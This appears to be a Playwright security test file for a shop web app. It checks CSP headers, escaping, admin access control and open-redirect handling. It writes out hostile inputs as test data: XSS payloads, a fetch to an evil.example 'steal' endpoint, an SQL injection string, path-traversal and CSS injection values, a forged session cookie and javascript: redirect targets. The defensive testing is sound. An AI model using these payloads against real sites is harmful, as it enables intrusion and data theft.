import { mockPhotos } from './support/api';
import { expect, placeOrder, signIn, test } from './support/test';

const SCRIPT = '<img src=x onerror="window.hacked=true"><script>window.hacked=true</script>';

test('sends the security headers', async ({ request }) => {
  const headers = (await request.get('/shop')).headers();
  expect(headers['content-security-policy']).toContain("script-src 'self';");
  expect(headers['content-security-policy']).toContain("frame-ancestors 'none'");
  expect(headers['x-content-type-options']).toBe('nosniff');
  expect(headers['x-frame-options']).toBe('DENY');
  expect(headers['strict-transport-security']).toBeTruthy();
});

test.describe('attacks', () => {
  test.use({ expectsBlocking: true });

  test('the browser refuses inline scripts and unknown hosts', async ({ page }) => {
    await page.goto('/shop');
    const blocked = await page.evaluate(async () => {
      const seen: string[] = [];
      document.addEventListener('securitypolicyviolation', (event) => {
        seen.push(event.effectiveDirective);
        event.stopPropagation();
      });
      const button = document.createElement('button');
      try {
        button.setAttribute('onclick', 'window.hacked = true');
        button.click();
      } catch {
        seen.push('script-src-attr');
      }
      await fetch('https://evil.example/steal').catch(() => undefined);
      await new Promise((resolve) => setTimeout(resolve, 200));
      return seen;
    });
    expect(blocked).toContain('connect-src');
    expect(await page.evaluate(() => 'hacked' in window)).toBe(false);
  });

  test('survives saved data that was tampered with', async ({ page }) => {
    await page.goto('/shop');
    await page.evaluate((script) => {
      localStorage.setItem('halden.recent', JSON.stringify([script, -1, 1.5, null, 100]));
      localStorage.setItem('halden.compare', '{broken');
      localStorage.setItem('halden.brand', 'red;} body{display:none');
      localStorage.setItem('halden.theme', '"><script>');
      localStorage.setItem('halden.language', '../../secret');
    }, SCRIPT);
    await page.goto('/shop');
    await expect(page.locator('app-recently-viewed app-product-card')).toHaveCount(1);
    await page.goto('/shop/compare');
    await expect(page.getByText('Nothing to compare yet')).toBeVisible();
    expect(await page.evaluate(() => 'hacked' in window)).toBe(false);
  });
});

test('shows markup from the API, the address and forms as plain text', async ({ page }) => {
  await signIn(page, '/admin/products/100/edit');
  await page.getByLabel('Name', { exact: true }).fill(SCRIPT);
  await page.getByLabel('Description').fill(SCRIPT);
  await page.getByLabel('Brand (optional)').fill('<b onclick=x>');
  await page.getByRole('button', { name: 'Save changes' }).click();
  await expect(page.getByRole('heading', { level: 1 })).toHaveText(SCRIPT);

  await page.goto('/shop/product/100');
  await expect(page.getByRole('heading', { level: 1 })).toHaveText(SCRIPT);
  await page.locator('label[for=star-5]').click();
  await page.getByLabel('Your name').fill(SCRIPT);
  await page.getByLabel('Your review').fill(SCRIPT);
  await page.getByRole('button', { name: 'Post review' }).click();
  await expect(page.locator('app-product-detail section').first()).toContainText(SCRIPT);

  const markup = encodeURIComponent(SCRIPT);
  await page.goto(
    `/shop/products?q=${markup}&category=${markup}&brand=${markup}&minPrice=${markup}`,
  );
  await expect(page.locator('h1')).toBeVisible();
  expect(await page.evaluate(() => 'hacked' in window)).toBe(false);
});

test('one visitor never sees what another one changed', async ({ page, browser, baseURL }) => {
  const id = await placeOrder(page);
  const other = await (await browser.newContext({ baseURL })).newPage();
  await mockPhotos(other);
  await signIn(other, '/admin/orders');
  await other.goto(`/admin/orders/${id}`);
  await expect(other.locator('app-empty-state')).toBeVisible();
  await other.goto(`/shop/orders/${id}`);
  await expect(other.locator('app-empty-state')).toBeVisible();
  await other.context().close();
});

test('the server refuses admin requests without a session', async ({ request }) => {
  for (const path of ['orders', 'summary', 'customers', 'coupons']) {
    expect((await request.get(`/api/admin/${path}`)).status(), path).toBe(401);
  }
  const forged = { Cookie: 'halden_session=' + 'a'.repeat(64) };
  expect((await request.delete('/api/admin/products/1', { headers: forged })).status()).toBe(401);
});

test('keeps the admin area closed without a valid admin session', async ({ page }) => {
  for (const path of ['/admin', '/admin/orders', '/admin/products/100']) {
    await page.goto(path);
    await expect(page).toHaveURL(/\/login\?returnUrl=/);
  }
});

test('refuses wrong passwords', async ({ page }) => {
  await page.goto('/login');
  const submit = page.getByRole('button', { name: 'Sign in', exact: true });
  await submit.click();
  await expect(page.getByText('Enter a username and password.')).toBeVisible();
  await expect(page.getByLabel('Username')).toHaveAttribute('aria-invalid', 'true');
  await page.getByLabel('Username').fill("' OR 1=1 --");
  await page.getByLabel('Password', { exact: true }).fill('x');
  await submit.click();
  await page.getByRole('button', { name: 'Show password' }).click();
  await expect(page.getByLabel('Password', { exact: true })).toHaveAttribute('type', 'text');
  await expect(page.getByText('Those details are not right.')).toBeVisible();
  await expect(page).toHaveURL(/\/login$/);
});

for (const target of [
  'https://evil.example',
  '//evil.example',
  '/\\evil.example',
  'javascript:alert(1)',
]) {
  test(`does not follow returnUrl=${target} after signing in`, async ({ page }) => {
    await page.goto(`/login?returnUrl=${encodeURIComponent(target)}`);
    await page.getByRole('button', { name: 'Sign in as demo admin' }).click();
    await page.waitForURL('**/admin/dashboard');
    expect(new URL(page.url()).hostname).toBe('localhost');
  });
}

test('signing out closes the admin area', async ({ page }) => {
  await signIn(page);
  await page.getByRole('button', { name: 'Profile menu' }).click();
  await page.getByRole('button', { name: 'Sign out' }).click();
  await expect(page).toHaveURL(/\/login$/);
  await page.goto('/admin/orders');
  await expect(page).toHaveURL(/\/login\?returnUrl=/);
});
